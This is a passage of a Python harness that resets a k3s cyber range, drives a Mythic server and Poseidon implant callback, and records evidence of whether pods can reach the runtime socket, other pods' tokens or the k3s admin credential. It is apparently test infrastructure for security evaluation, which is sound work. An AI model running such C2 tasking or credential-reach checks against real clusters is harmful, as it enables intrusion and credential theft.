            _, mounts, _ = node_step(binding, ["mounts", "--expect-target-uid", target_uid, "--baseline-json",
                                               json.dumps(baseline_rows)], wait_host=args.wait_host)
        ev.update({"acl": {"digest": acl.get("digest"), "target_uid": acl.get("target_uid"),
                           "problems": list((acl.get("readback") or {}).get("problems") or [])
                           + list(acl.get("failures") or [])},
                   "reach": {"extra_count": reach.get("extra_count"), "failures": reach.get("failures") or []},
                   "mounts": {"added": mounts.get("added") or [], "rw": mounts.get("rw") or [],
                              "failures": mounts.get("failures") or []},
                   **_reach_flags(reach)})
    else:
        ev.update({"acl": None, "reach": {"extra_count": 0, "failures": []},
                   "mounts": {"added": [], "rw": [], "failures": []},
                   "runtime_socket_reachable": False, "root_group_pod_log_readable": False,
                   "unrelated_pod_token_readable": False, "k3s_admin_credential_readable": False})
    # The target pod the reset bound the ACL to must still be the one the node sees at the end of the run.
    # None: that read returned no record (the gate or reach catches it); "": the target pod is gone.
    seen = sorted(uid for uid in current_targets if uid is not None)
    ev["target_uids_seen"] = seen
    ev["unbound_replacement"] = any(uid != target_uid for uid in seen)
    rows = (await mythic.query(CALLBACKS_QUERY, {"operationId": operation_id})).get("callback") or []
    ev["callback_count"] = len([r for r in rows
                                if ((r.get("payload") or {}).get("payloadtype") or {}).get("name") == "poseidon"])
    if args.expect_baseline:
        problems = k3s_range.compare_baseline(json.loads(Path(args.expect_baseline).read_text()),
                                              k3s_range.preflight(binding))
        ev.update({"baseline_unchanged": not problems, "baseline_problems": problems})
    else:
        ev.update({"baseline_unchanged": None, "baseline_problems": []})
    ev["node_reached"] = probe_ok or bool(probe.get("rbac"))
    k3s_reset.write_record(run_dir / "evidence.json", ev)
    return ev


# CLI -----------------------------------------------------------------------------------------------------------

def build_parser():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    base = argparse.ArgumentParser(add_help=False)
    base.add_argument("--binding", default=str(k3s_range.DEFAULT_BINDING))
    base.add_argument("--registry", default=str(REGISTRY))
    base.add_argument("--range-id", required=True)
    base.add_argument("--layout", choices=LAYOUTS, required=True)
    base.add_argument("--snapshot", required=True)
    base.add_argument("--operation", required=True, help="the fresh Mythic operation of this run")
    base.add_argument("--mythic-server", default="127.0.0.1")
    base.add_argument("--mythic-user", default="mythic_admin")
    base.add_argument("--mythic-env", default=None, help="Mythic .env (default: MYTHIC_ENV_PATH)")
    live = argparse.ArgumentParser(add_help=False)
    live.add_argument("--payload-file", required=True, help="the prebuilt Poseidon payload (private)")
    live.add_argument("--c2-file", required=True, help="file holding the callback IPV4:PORT (private)")
    live.add_argument("--capacity-sample", required=True, help="a check_host_capacity.py JSON line")
    sub = parser.add_subparsers(dest="command", required=True)
    ready = sub.add_parser("readiness", parents=[base, live])
    ready.add_argument("--record", help="new private file for the readiness record")
    reset_p = sub.add_parser("reset", parents=[base, live])
    reset_p.add_argument("--run-dir", required=True, help="new private directory for the run's records")
    reset_p.add_argument("--wait-host", type=int, default=900)
    reset_p.add_argument("--callback-timeout", type=int, default=600)
    reset_p.add_argument("--task-timeout", type=int, default=180)
    reset_p.add_argument("--yes", action="store_true")
    wit = sub.add_parser("witness", parents=[base])
    wit.add_argument("--run-dir", required=True, help="the reset's run directory for this restore")
    wit.add_argument("--task-timeout", type=int, default=180)
    wit.add_argument("--yes", action="store_true")
    ev = sub.add_parser("evidence", parents=[base])
    ev.add_argument("--run-dir", required=True, help="the reset's run directory for this restore")
    ev.add_argument("--wait-host", type=int, default=900)
    ev.add_argument("--expect-baseline", help="a preflight record to compare the other ranges against")
    return parser


async def _main(args, binding, registry, entry) -> int:
    mythic = await connect_mythic(args)
    if args.command == "readiness":
        record = await readiness(args, binding, registry, entry, mythic)
        if args.record:
            k3s_reset.write_record(args.record, record)
        print(json.dumps({"ok": record["ok"], "failures": record["failures"]}, indent=2))
        return OK if record["ok"] else NOT_READY
    if args.command == "witness":
        try:
            record = await witness(args, binding, mythic, timeout=args.task_timeout)
        except StepFailed as exc:
            print(str(exc), file=sys.stderr)
            return FAILED
        print(json.dumps({"route_found": bool(record.get("route_fragment_sha256")),
                          "secret_found": bool(record.get("secret_fragment_sha256")),
                          "requests": len(record["requests"])}, indent=2))
        return OK
    if args.command == "evidence":
        record = await evidence(args, binding, mythic)
        print(json.dumps({"callback_count": record.get("callback_count"),
                          "egress": record.get("egress"), "reach_extra": (record.get("reach") or {}).get(
                              "extra_count")}, indent=2))
        return OK
    code = await reset(args, binding, registry, entry, mythic)
    summary = json.loads((Path(args.run_dir) / "run.json").read_text(encoding="utf-8"))
    print(json.dumps({key: summary.get(key) for key in ("ok", "exit_code", "failed_step", "failure",
                                                         "callback_display_id", "benign_task_display_id",
                                                         "cleanup")}, indent=2))
    return code


def main(argv=None) -> int:
    args = build_parser().parse_args(argv)
    try:
        binding = k3s_range.load_binding(args.binding)
        k3s_range.require_bound(args.range_id, binding)
        registry = load_registry(args.registry)
        entry = registry_entry(registry, binding, args.snapshot, args.layout)
        if args.command in ("reset", "witness"):
            if not args.yes:
                verb = ("changes the range, the node and Mythic tasking" if args.command == "reset"
                        else "issues Poseidon tasks on the live callback")
                print(f"{args.command} {verb}; pass --yes", file=sys.stderr)
                return REFUSED
        if args.command == "reset" and Path(args.run_dir).exists():
            print("the run directory already exists; name a new one", file=sys.stderr)
            return REFUSED
        if args.command in ("witness", "evidence") and not (Path(args.run_dir) / "run.json").is_file():
            print("the run directory has no run.json; run reset first", file=sys.stderr)
            return REFUSED
        if args.command == "readiness" and args.record and Path(args.record).exists():
            print("the record file already exists; name a new one", file=sys.stderr)
            return REFUSED
    except (k3s_range.RangeBindingError, OSError, ValueError) as exc:
        print(str(exc), file=sys.stderr)
        return REFUSED
    return asyncio.run(_main(args, binding, registry, entry))


if __name__ == "__main__":
    raise SystemExit(main())
